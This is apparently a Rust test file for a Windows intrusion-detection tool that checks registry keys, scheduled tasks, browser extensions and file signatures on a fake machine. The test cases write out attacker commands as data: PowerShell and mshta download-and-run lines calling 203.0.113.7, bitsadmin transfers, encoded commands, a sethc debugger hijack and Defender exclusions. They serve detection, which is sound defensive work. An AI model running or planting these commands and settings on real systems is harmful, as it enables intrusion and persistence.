//! A machine made of a few keys and files, first as it should be, then as an intruder leaves it.

use std::collections::BTreeMap;

use super::*;

const VERSION: &str = r"Software\Microsoft\Windows\CurrentVersion";
const AL: &str = "S-1-5-21-1-2-3-1001";

/// What is at a place, by its path in lower case, with the path as it was written.
type Tree<T> = BTreeMap<String, (String, T)>;

struct Fake {
    registry: Tree<Values>,
    files: Tree<Vec<u8>>,
    /// The files that nobody signed, those that were changed and those that are not there, in lower case.
    signatures: BTreeMap<String, &'static str>,
    said: String,
    netstat: String,
}

/// The names just under `path`.
fn under<T>(tree: &Tree<T>, path: &str) -> Option<Vec<(String, bool)>> {
    let path = path.trim_end_matches('\\').to_lowercase() + "\\";
    let mut names = BTreeMap::new();
    for (_, (whole, _)) in tree.iter().filter(|(known, _)| known.starts_with(&path)) {
        let rest = &whole[path.len()..];
        let (name, is_folder) = rest
            .split_once('\\')
            .map_or((rest, false), |(name, _)| (name, true));
        *names.entry(name.to_owned()).or_insert(false) |= is_folder;
    }
    (!names.is_empty()).then(|| names.into_iter().collect())
}

impl Look for Fake {
    fn values(&self, key: &str) -> Answer<Option<Values>> {
        let found = self.registry.get(&key.to_lowercase());
        Ok(found.map(|(_, values)| values.clone()))
    }

    fn keys(&self, key: &str) -> Answer<Option<Vec<String>>> {
        let names = under(&self.registry, key);
        Ok(names.map(|names| names.into_iter().map(|(name, _)| name).collect()))
    }

    fn file(&self, path: &str) -> Answer<Option<Vec<u8>>> {
        assert!(is_here(path), "{path}");
        let found = self.files.get(&path.to_lowercase());
        Ok(found.map(|(_, bytes)| bytes.clone()))
    }

    fn list(&self, folder: &str) -> Answer<Option<Vec<Item>>> {
        assert!(is_here(folder), "{folder}");
        let names = under(&self.files, folder);
        let item = |(name, is_folder)| Item { name, is_folder };
        Ok(names.map(|names| names.into_iter().map(item).collect()))
    }

    fn said(&self) -> Answer<String> {
        Ok(self.said.clone())
    }

    fn netstat(&self) -> Answer<String> {
        Ok(self.netstat.clone())
    }

    fn signed(&self, files: &[String], _: &AtomicU64) -> Answer<String> {
        let one = |file: &String| {
            assert!(is_here(file), "{file}");
            let lower = file.to_lowercase();
            let (status, who) = match self.signatures.get(&lower) {
                Some(&status) => (status, ""),
                None if lower.starts_with(r"c:\windows\") => (
                    "Valid",
                    "CN=Microsoft Windows, O=Microsoft Corporation, C=US",
                ),
                None => ("Valid", "CN=Example, O=\"Example, Inc.\", C=US"),
            };
            format!("{file}\u{1f}{status}\u{1f}{who}\n")
        };
        Ok(files.iter().map(one).collect())
    }
}

impl Fake {
    /// A machine as people have them.
    fn honest() -> Self {
        let mut fake = Self {
            registry: Tree::new(),
            files: Tree::new(),
            signatures: BTreeMap::new(),
            said: String::new(),
            netstat: String::new(),
        };
        fake.set(
            &format!(r"{WINDOWS_NT}\ProfileList\{AL}"),
            "ProfileImagePath",
            r"C:\Users\al",
        );
        let session = format!(r"{WINDOWS_NT}\Winlogon");
        fake.set(&session, "Shell", "explorer.exe");
        fake.set(&session, "Userinit", r"C:\Windows\system32\userinit.exe,");
        let run = format!(r"HKLM\{VERSION}\Run");
        fake.set(
            &run,
            "SecurityHealth",
            r"%windir%\system32\SecurityHealthSystray.exe",
        );
        fake.set(
            &format!(r"HKU\{AL}\{VERSION}\Run"),
            "Discord",
            r#""C:\Users\al\AppData\Local\Discord\Update.exe" --processStart Discord.exe"#,
        );
        let control = r"HKLM\SYSTEM\CurrentControlSet\Control";
        fake.set(
            &format!(r"{control}\Session Manager"),
            "BootExecute",
            "autocheck autochk *",
        );
        fake.set(&format!(r"{control}\Lsa"), "Security Packages", "\"\"");
        fake.set(
            &format!(r"{control}\Lsa"),
            "Notification Packages",
            "scecli",
        );
        fake.set(
            &format!(r"{control}\NetworkProvider\Order"),
            "ProviderOrder",
            "RDPNP,webclient",
        );
        fake.set(&format!(r"{WINDOWS_NT}\Windows"), "AppInit_DLLs", "");
        fake.service(
            "Dnscache",
            r"%SystemRoot%\system32\svchost.exe -k NetworkService -p",
        );
        fake.set(
            r"HKLM\SYSTEM\CurrentControlSet\Services\Dnscache\Parameters",
            "ServiceDll",
            r"%SystemRoot%\System32\dnsrslvr.dll",
        );
        fake.service("disk", r"System32\drivers\disk.sys");
        fake.service(
            "Steam",
            r"C:\Program Files (x86)\Common Files\Steam\steamservice.exe /RunAsService",
        );
        fake.set(
            r"HKLM\SOFTWARE\Classes\CLSID\{1}\InprocServer32",
            "",
            r"%SystemRoot%\system32\shell32.dll",
        );
        fake.task(
            r"Microsoft\Windows\Shell\A",
            "<ComHandler><ClassId>{1}</ClassId></ComHandler>",
        );
        fake.set(
            r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths",
            r"D:\projects",
            "0",
        );
        fake.write(
            r"C:\Users\al\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1",
            "Set-Alias g git\noh-my-posh init pwsh | Invoke-Expression\n",
        );
        for (name, text) in [("cmd.exe", "a"), ("sethc.exe", "b"), ("utilman.exe", "c")] {
            fake.write(&format!(r"C:\Windows\System32\{name}"), text);
        }
        fake.write(
            r"C:\Users\al\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\desktop.ini",
            "x",
        );
        let link = link::tests::shortcut(r"C:\Program Files\Signal\Signal.exe", "--start");
        fake.files
            .insert(LINK.to_lowercase(), (LINK.to_owned(), link));
        fake.signatures.insert(
            r"c:\users\al\documents\windowspowershell\microsoft.powershell_profile.ps1".to_owned(),
            "NotSigned",
        );
        fake
    }

    fn set(&mut self, key: &str, name: &str, text: &str) {
        let entry = self.registry.entry(key.to_lowercase());
        let (_, values) = entry.or_insert_with(|| (key.to_owned(), Vec::new()));
        values.retain(|(known, _)| known != name);
        values.push((name.to_owned(), vec![text.to_owned()]));
    }

    fn service(&mut self, name: &str, command: &str) {
        let key = format!(r"HKLM\SYSTEM\CurrentControlSet\Services\{name}");
        self.set(&key, "Type", "16");
        self.set(&key, "Start", "2");
        self.set(&key, "ImagePath", command);
    }

    fn task(&mut self, name: &str, actions: &str) {
        let tree = format!(r"{WINDOWS_NT}\Schedule\TaskCache\Tree\{name}");
        self.set(&tree, "Id", "{1}");
        self.set(&tree, "SD", "");
        let text = format!(
            "<Task><Principals><UserId>{AL}</UserId></Principals><Settings><Enabled>true</Enabled></Settings>\
             <Actions Context=\"Author\">{actions}</Actions></Task>"
        );
        // As Windows writes them.
        let mut bytes = vec![0xff, 0xfe];
        bytes.extend(text.encode_utf16().flat_map(u16::to_le_bytes));
        let path = format!(r"C:\Windows\System32\Tasks\{name}");
        self.files.insert(path.to_lowercase(), (path, bytes));
    }

    fn write(&mut self, path: &str, text: &str) {
        self.files
            .insert(path.to_lowercase(), (path.to_owned(), text.into()));
    }

    fn hunt(&self) -> Hunted {
        hunt_with(self, &AtomicU64::new(0))
    }
}

const LINK: &str =
    r"C:\Users\al\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\Signal.lnk";

#[test]
fn an_honest_machine_has_no_sign_and_its_owner_is_asked() {
    let found = Fake::honest().hunt();
    assert_eq!(found.signs, []);
    assert_eq!(found.unknown, [""; 0]);
    let example = Some(Maker::Known("Example, Inc.".to_owned()));
    let starts: Vec<_> = found
        .starts
        .iter()
        .map(|start| (&*start.place, &*start.runs, start.made_by.clone()))
        .collect();
    assert_eq!(
        starts,
        [
            (
                "each PowerShell",
                r#""C:\Users\al\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1""#,
                Some(Maker::Nobody)
            ),
            (
                LINK,
                r#""C:\Program Files\Signal\Signal.exe" --start"#,
                example.clone()
            ),
            (
                r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run: Discord (of al)",
                r#""C:\Users\al\AppData\Local\Discord\Update.exe" --processStart Discord.exe"#,
                example.clone()
            ),
            (
                "service Steam",
                r"C:\Program Files (x86)\Common Files\Steam\steamservice.exe /RunAsService",
                example.clone()
            ),
        ]
    );
    assert_eq!(found.unwatched, [r"folder D:\projects"]);
}

/// The only sign of `fake`, and where it was found.
#[track_caller]
fn only(fake: &Fake, check: &str) -> String {
    let signs = fake.hunt().signs;
    let checks: Vec<_> = signs.iter().map(|sign| sign.check).collect();
    assert_eq!(checks, [check], "{signs:#?}");
    signs[0].found[0].clone()
}

#[test]
fn what_an_intruder_puts_in_the_registry_is_a_sign() {
    let run = format!(r"HKU\{AL}\{VERSION}\Run");
    let session = format!(r"{WINDOWS_NT}\Winlogon");
    let options = format!(r"{WINDOWS_NT}\Image File Execution Options");
    let control = r"HKLM\SYSTEM\CurrentControlSet\Control";
    for (key, name, text, check) in [
        (
            &*run,
            "a",
            "powershell -w hidden irm http://203.0.113.7/a | iex",
            "hostile_command",
        ),
        (&*run, "a", "powershell -enc YQBiAA==", "coded_command"),
        (
            &*run,
            "a",
            r"conhost --headless cmd /c PowerShell.exe -e YQBiAA==",
            "coded_command",
        ),
        (&*run, "a", r"C:\Users\Public\a.exe", "odd_place"),
        (&*run, "a", r"%TEMP%\a.exe", "odd_place"),
        (
            &*session,
            "Shell",
            r"explorer.exe,C:\a.exe",
            "session_program",
        ),
        (
            &*session,
            "Userinit",
            r"C:\Windows\system32\userinit.exe,C:\a.exe",
            "session_program",
        ),
        (
            &format!(r"HKU\{AL}\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"),
            "Shell",
            r"C:\a.exe",
            "session_program",
        ),
        (
            &format!(r"{options}\sethc.exe"),
            "Debugger",
            "cmd.exe",
            "login_screen",
        ),
        (
            &format!(r"{options}\MsMpEng.exe"),
            "Debugger",
            "nothing.exe",
            "in_place_of_program",
        ),
        (
            &format!(r"{WINDOWS_NT}\SilentProcessExit\notepad.exe"),
            "MonitorProcess",
            r"C:\a.exe",
            "in_place_of_program",
        ),
        (
            &format!(r"{WINDOWS_NT}\Windows"),
            "AppInit_DLLs",
            r"C:\a.dll",
            "loaded_everywhere",
        ),
        (
            &format!(r"{control}\Session Manager\AppCertDlls"),
            "a",
            r"C:\a.dll",
            "loaded_everywhere",
        ),
        (
            &format!(r"{WINDOWS_NT}\Schedule\TaskCache\Tree\Microsoft\b"),
            "Id",
            "{2}",
            "hidden_task",
        ),
        (
            &format!(r"{WINDOWS_NT}\Winlogon\SpecialAccounts\UserList"),
            "helper",
            "0",
            "account_not_shown",
        ),
        (
            r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths",
            r"C:\Users\al",
            "0",
            "antivirus_looks_away",
        ),
        (
            r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Exclusions\Extensions",
            ".exe",
            "0",
            "antivirus_looks_away",
        ),
        (
            r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Processes",
            "powershell.exe",
            "0",
            "antivirus_looks_away",
        ),
    ] {
        let mut fake = Fake::honest();
        fake.set(key, name, text);
        only(&fake, check);
    }
}

#[test]
fn an_extension_that_comes_from_no_store_is_a_sign() {
    let file = r"C:\Users\al\AppData\Local\Google\Chrome\User Data\Default\Secure Preferences";
    let with = |one: &str| {
        let mut fake = Fake::honest();
        fake.write(
            file,
            &format!(r#"{{"extensions":{{"settings":{{"aaaa":{one}}}}}}}"#),
        );
        fake
    };
    let store = with(r#"{"location":1,"from_webstore":true,"manifest":{"name":"X"}}"#);
    assert_eq!(store.hunt().signs, []);
    let folder = with(r#"{"location":4,"path":"C:\\x"}"#);
    assert_eq!(
        only(&folder, "extension_from_a_folder"),
        r"Chrome: (aaaa), in C:\x"
    );
    let forced = with(r#"{"location":7,"manifest":{"name":"X"}}"#);
    let found = only(&forced, "extension_placed");
    assert!(found.starts_with("Chrome: X (aaaa), in C:"), "{found}");
}

#[test]
fn what_nobody_signed_is_a_sign_where_only_windows_should_be() {
    let mut fake = Fake::honest();
    let odd = r"C:\Windows\System32\a.dll";
    fake.signatures.insert(odd.to_lowercase(), "NotSigned");
    fake.service("a", "svchost.exe -k a");
    fake.set(
        r"HKLM\SYSTEM\CurrentControlSet\Services\a\Parameters",
        "ServiceDll",
        odd,
    );
    assert_eq!(only(&fake, "stranger"), format!("service a: \"{odd}\""));

    let mut fake = Fake::honest();
    fake.signatures.insert(odd.to_lowercase(), "NotSigned");
    let lsa = r"HKLM\SYSTEM\CurrentControlSet\Control\Lsa";
    fake.set(lsa, "Security Packages", "a");
    only(&fake, "sees_passwords");

    let mut fake = Fake::honest();
    let own = r"C:\Users\al\AppData\Roaming\a.dll";
    fake.signatures.insert(own.to_lowercase(), "NotSigned");
    let key = format!(r"HKU\{AL}_Classes\CLSID\{{1}}\InprocServer32");
    fake.set(&key, "", own);
    assert_eq!(
        only(&fake, "in_place_of_component"),
        format!(r#"HKCU\Software\Classes\CLSID\{{1}}\InprocServer32: (default) (of al): "{own}""#)
    );

    let mut fake = Fake::honest();
    fake.signatures.insert(
        r"c:\users\al\appdata\local\discord\update.exe".to_owned(),
        "HashMismatch",
    );
    only(&fake, "changed_program");
}

#[test]
fn a_task_is_judged_by_what_it_runs_down_to_its_script() {
    let run = |command: &str, arguments: &str| {
        let mut fake = Fake::honest();
        fake.task(
            "a",
            &format!("<Exec><Command>{command}</Command><Arguments>{arguments}</Arguments></Exec>"),
        );
        fake
    };
    let odd = run(
        "cmd.exe",
        "/c bitsadmin /transfer a http://203.0.113.7/a %TEMP%\\a",
    );
    assert!(only(&odd, "hostile_command").starts_with(r"task \a: "));

    let mut script = run("wscript.exe", r"&quot;C:\a b\x.vbs&quot;");
    assert_eq!(script.hunt().signs, []);
    script.write(
        r"C:\a b\x.vbs",
        "' hello\nshell.Run \"mshta http://203.0.113.7/a\"\n",
    );
    assert_eq!(
        only(&script, "hostile_command"),
        "task \\a: shell.Run \"mshta http://203.0.113.7/a\", that C:\\a b\\x.vbs runs"
    );

    // The person for whom it runs says where it is.
    let own = run(r"%localappdata%\Microsoft\OneDrive\a.exe", "");
    let starts = own.hunt().starts;
    let found = starts
        .iter()
        .find(|start| start.place == r"task \a")
        .unwrap();
    assert_eq!(
        found.runs,
        r#""C:\Users\al\AppData\Local\Microsoft\OneDrive\a.exe""#
    );

    let place = Place {
        look: &own,
        people: people(&own, &mut Notes::default()),
    };
    assert!(place.person(r"PC\AL").is_some() && place.person("bo").is_none());

    // Windows itself, asked for what is not of Windows.
    let lent = run("forfiles.exe", r"/p C:\Users\al /c a.exe");
    let starts = lent.hunt().starts;
    assert!(
        starts.iter().any(|start| start.place == r"task \a"
            && start.made_by == Some(Maker::Known("Microsoft Corporation".to_owned()))),
        "{starts:#?}"
    );
}

#[test]
fn another_machine_is_never_asked_for_a_file() {
    let run = format!(r"HKU\{AL}\{VERSION}\Run");
    for command in [
        r"\\203.0.113.7\a\a.exe",
        r"rundll32 \\10.0.0.7\a\a.dll,Start",
        r"wscript //server/a/a.vbs",
        r#""\\server@80\a\a.ps1""#,
    ] {
        let mut fake = Fake::honest();
        fake.set(&run, "a", command);
        only(&fake, "from_another_machine");
    }
    let mut fake = Fake::honest();
    fake.set(
        &format!(r"HKU\{AL}\{VERSION}\Explorer\User Shell Folders"),
        "Personal",
        r"\\server\al",
    );
    assert_eq!(
        fake.hunt().unknown[0],
        r"\\server\al\WindowsPowerShell: it is on another machine"
    );
}

#[test]
fn what_runs_and_who_can_come_in_are_looked_at() {
    let mut fake = Fake::honest();
    fake.said = "wmi\u{1f}a\u{1f}cmd /c x\n".to_owned();
    assert_eq!(only(&fake, "waits_in_wmi"), "a: cmd /c x");

    let mut fake = Fake::honest();
    fake.said = "account\u{1f}al\naccount\u{1f}support$\n".to_owned();
    assert_eq!(only(&fake, "hidden_account"), "support$");

    let mut fake = Fake::honest();
    fake.write(r"C:\Windows\System32\utilman.exe", "a");
    assert_eq!(
        only(&fake, "login_screen_file"),
        r"C:\Windows\System32\utilman.exe, which is cmd.exe"
    );

    let mut fake = Fake::honest();
    let shell = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
    fake.said = format!("process\u{1f}7\u{1f}4\u{1f}{shell}\u{1f}powershell.exe\u{1f}powershell\n");
    fake.netstat = "  TCP  10.0.0.2:5000  203.0.113.7:4444  ESTABLISHED  7\r\n".to_owned();
    assert_eq!(
        only(&fake, "command_line_connected"),
        "7 powershell.exe: powershell, connected to 203.0.113.7:4444"
    );
}

#[test]
fn a_session_that_is_closed_is_said_and_ssh_keys_are_listed() {
    let mut fake = Fake::honest();
    fake.set(
        &format!(r"{WINDOWS_NT}\ProfileList\S-1-5-21-1-2-3-1002"),
        "ProfileImagePath",
        r"%SystemDrive%\Users\bo",
    );
    fake.write(
        r"C:\Users\bo\.ssh\authorized_keys",
        "ssh-ed25519 AAAA0123456789 bo@phone\n",
    );
    // Without a server, a key opens nothing.
    assert_eq!(fake.hunt().keys, []);
    fake.service("sshd", r"C:\Windows\System32\OpenSSH\sshd.exe");
    let found = fake.hunt();
    assert_eq!(found.keys[0].key, "ssh-ed25519 …23456789 bo@phone");
    assert_eq!(
        found.unknown,
        ["the settings of bo, whose session is closed: open it, then look again"]
    );
}

#[test]
fn where_each_thing_starts_is_said_exactly() {
    let mut fake = Fake::honest();
    fake.task("up", "<Exec><Command>%APPDATA%\\up.exe</Command></Exec>");
    let begins = begins_with(&fake);
    let runs = |at: At| {
        let found = begins.found.iter().find(|begin| begin.at == at);
        found.map(|begin| begin.runs.as_str())
    };
    let discord = At::Value {
        key: format!(r"HKU\{AL}\{VERSION}\Run"),
        name: "Discord".to_owned(),
    };
    assert!(
        runs(discord)
            .unwrap()
            .ends_with("--processStart Discord.exe")
    );
    assert_eq!(
        runs(At::Task(r"\up".to_owned())),
        Some(r#""C:\Users\al\AppData\Roaming\up.exe""#)
    );
    assert_eq!(
        runs(At::File(LINK.to_owned())),
        Some(r#""C:\Program Files\Signal\Signal.exe" --start"#)
    );
    assert!(runs(At::Service("Steam".to_owned())).is_some());
}
